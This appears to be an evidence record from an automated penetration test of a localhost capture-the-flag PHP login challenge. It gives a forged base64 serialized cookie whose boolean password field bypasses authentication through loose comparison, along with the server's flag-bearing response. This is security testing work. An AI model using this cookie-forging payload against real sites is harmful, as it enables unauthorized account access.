# Action Call Record

## Action

- Name: save_evidence
- Human Readable Thought: 

## Params

```json
{"@action":"save_evidence","evidence_content":"主体: http://127.0.0.1:32921/index.php (AUTH 04, PHP 5.6.40)。\n动作: 失败登录 POST username=admin\u0026password=wrongpass 返回 302 并下发 Set-Cookie: creds=base64(serialize(array('username'=\u003e'admin','password'=\u003e'wrongpass')))，即 a:2:{s:8:\"username\";s:5:\"admin\";s:8:\"password\";s:9:\"wrongpass\";}。该 cookie 被服务端 base64 解码后 unserialize 并作为数组读取（对象注入 stdClass 时报 Fatal error: Cannot use object of type stdClass as array on line 83），认证判定基于反序列化出的数组字段。\n验证: 直接 GET /index.php 携带 Cookie: creds=YToyOntzOjg6InVzZXJuYW1lIjtzOjU6ImFkbWluIjtzOjg6InBhc3N3b3JkIjtiOjE7fQ== （解码为 a:2:{s:8:\"username\";s:5:\"admin\";s:8:\"password\";b:1;}）→ HTTP 200，body 含 \"\u003ch2\u003eWelcome Admin\u003c/h2\u003e\" 与 \"flag{f42b6ccb-617d-4aad-b3ea-f96f1d1c85a3}\"。对照: password 为字符串 admin / i:1 / N; / s:0:\"\" / 数组时均返回 \"Oh Sorry but...you are not the admin :(\"，仅布尔 true 通过，证明是松散比较（bool true == 非空字符串）导致绕过。\n控制含义: 认证状态完全由客户端可控 cookie 的 PHP 序列化内容决定，攻击者无需口令即可伪造 admin 会话并读取 flag。","evidence_id":"auth04-cookie-deserialize-bypass","identifier":"evidence_auth04_bypass","tool_name":"do_http_request"}
```

